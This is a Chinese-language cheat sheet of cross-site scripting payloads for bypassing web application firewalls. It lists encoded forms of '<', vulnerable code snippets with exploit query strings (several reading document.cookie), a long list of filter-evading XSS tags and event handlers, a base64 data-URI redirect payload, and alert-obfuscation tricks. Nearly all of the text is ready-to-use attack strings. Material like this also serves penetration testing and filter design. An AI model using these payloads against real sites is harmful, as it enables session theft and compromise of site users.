- `&LT`
- `&LT;`
- `&#60`
- `&#060`
- `&#0060`
- `&#00060`
- `&#000060`
- `&#0000060`
- `&#60;`
- `&#060;`
- `&#0060;`
- `&#00060;`
- `&#000060;`
- `&#0000060;`
- `&#x3c`
- `&#x03c`
- `&#x003c`
- `&#x0003c`
- `&#x00003c`
- `&#x000003c`
- `&#x3c;`
- `&#x03c;`
- `&#x003c;`
- `&#x0003c;`
- `&#x00003c;`
- `&#x000003c;`
- `&#X3c`
- `&#X03c`
- `&#X003c`
- `&#X0003c`
- `&#X00003c`
- `&#X000003c`
- `&#X3c;`
- `&#X03c;`
- `&#X003c;`
- `&#X0003c;`
- `&#X00003c;`
- `&#X000003c;`
- `&#x3C`
- `&#x03C`
- `&#x003C`
- `&#x0003C`
- `&#x00003C`
- `&#x000003C`
- `&#x3C;`
- `&#x03C;`
- `&#x003C;`
- `&#x0003C;`
- `&#x00003C;`
- `&#x000003C;`
- `&#X3C`
- `&#X03C`
- `&#X003C`
- `&#X0003C`
- `&#X00003C`
- `&#X000003C`
- `&#X3C;`
- `&#X03C;`
- `&#X003C;`
- `&#X0003C;`
- `&#X00003C;`
- `&#X000003C;`
- `\x3c`
- `\x3C`
- `\u003c`
- `\u003C`

## 繞過 WAF 的方法：跨站腳本

### 一般問題

#### 儲存型 XSS

如果攻擊者設法讓 XSS 通過過濾器，WAF 就無法阻止攻擊的進行。

#### JavaScript 中的反射型 XSS

範例：

```js
<script> ... setTimeout(\\"writetitle()\\",$\_GET\[xss\]) ... </script>
```

利用方式：

```js
/?xss=500); alert(document.cookie);//
```

#### DOM 型 XSS

Example:

```js
<script> ... eval($\_GET\[xss\]); ... </script>
```

利用方式：

```js
/?xss=document.cookie
```

#### 透過請求重新導向的 XSS

有漏洞的程式碼：

```js
...
header('Location: '.$_GET['param']);
...
```

以及：

```js
...
header('Refresh: 0; URL='.$_GET['param']);
...
```

這個請求不會通過 WAF：

```html
/?param=<javascript:alert(document.cookie>)
```

這個請求會通過 WAF，並在某些瀏覽器中執行 XSS 攻擊：

```html
/?param=<data:text/html;base64,PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4=
```

### XSS 的 WAF 繞過字串

<!-- markdownlint-disable MD038-->
- `<Img src = x onerror = "javascript: window.onerror = alert; throw XSS">`
- `<Video> <source onerror = "javascript: alert (XSS)">`
- `<Input value = "XSS" type = text>`
- `<applet code="javascript:confirm(document.cookie);">`
- `<isindex x="javascript:" onmouseover="alert(XSS)">`
- `"></SCRIPT>">'><SCRIPT>alert(String.fromCharCode(88,83,83))</SCRIPT>`
- `"><img src="x:x" onerror="alert(XSS)">`
- `"><iframe src="javascript:alert(XSS)">`
- `<object data="javascript:alert(XSS)">`
- `<isindex type=image src=1 onerror=alert(XSS)>`
- `<img src=x:alert(alt) onerror=eval(src) alt=0>`
- `<img  src="x:gif" onerror="window['al\u0065rt'](0)"></img>`
- `<iframe/src="data:text/html,<svg onload=alert(1)>">`
- `<meta content="&NewLine; 1 &NewLine;; JAVASCRIPT&colon; alert(1)" http-equiv="refresh"/>`

```html
<svg><script xlink:href=data&colon;,window.open('https://www.google.com/')></script
```

- `<meta http-equiv="refresh" content="0;url=javascript:confirm(1)">`
- `<iframe src=javascript&colon;alert&lpar;document&period;location&rpar;>`
- `<form><a href="javascript:\u0061lert(1)">X`
- `</script><img/*%00/src="worksinchrome&colon;prompt(1)"/%00*/onerror='eval(src)'>`
- `<style>//*{x:expression(alert(/xss/))}//<style></style>`

 滑鼠移過時：

- `<img src="/" =_=" title="onerror='prompt(1)'">`
- `<a aa aaa aaaa aaaaa aaaaaa aaaaaaa aaaaaaaa aaaaaaaaa aaaaaaaaaa href=j&#97v&#97script:&#97lert(1)>ClickMe`

```html
<script x> alert(1) </script 1=2
```

- `<form><button formaction=javascript&colon;alert(1)>CLICKME`
- `<input/onmouseover="javaSCRIPT&colon;confirm&lpar;1&rpar;"`
- `<iframe src="data:text/html,%3C%73%63%72%69%70%74%3E%61%6C%65%72%74%28%31%29%3C%2F%73%63%72%69%70%74%3E"></iframe>`
- `<OBJECT CLASSID="clsid:333C7BC4-460F-11D0-BC04-0080C7055A83"><PARAM NAME="DataURL" VALUE="javascript:alert(1)"></OBJECT> `
<!-- markdownlint-enable MD038-->

### 過濾器繞過的 Alert 混淆

- `(alert)(1)`
- `a=alert,a(1)`
- `[1].find(alert)`
- `top["al"+"ert"](1)`
- `top[/al/.source+/ert/.source](1)`
- `al\u0065rt(1)`
- `top['al\145rt'](1)`
- `top['al\x65rt'](1)`
- `top[8680439..toString(30)](1)`
- `alert?.()`
- `(alert())`

酬載應包含前導與結尾的反引號（backtick）：

```js
&#96;`${alert``}`&#96;
```

## 參考資料

- [MDN：跨站腳本（Cross-Site Scripting，XSS）](https://developer.mozilla.org/en-US/docs/Web/Security/Attacks/XSS)
- [CWE-79：網頁產生期間輸入的不當中和（Improper Neutralization of Input During Web Page Generation）](https://cwe.mitre.org/data/definitions/79.html)
- [PortSwigger：跨站腳本（XSS）Cheat Sheet](https://portswigger.net/web-security/cross-site-scripting/cheat-sheet)
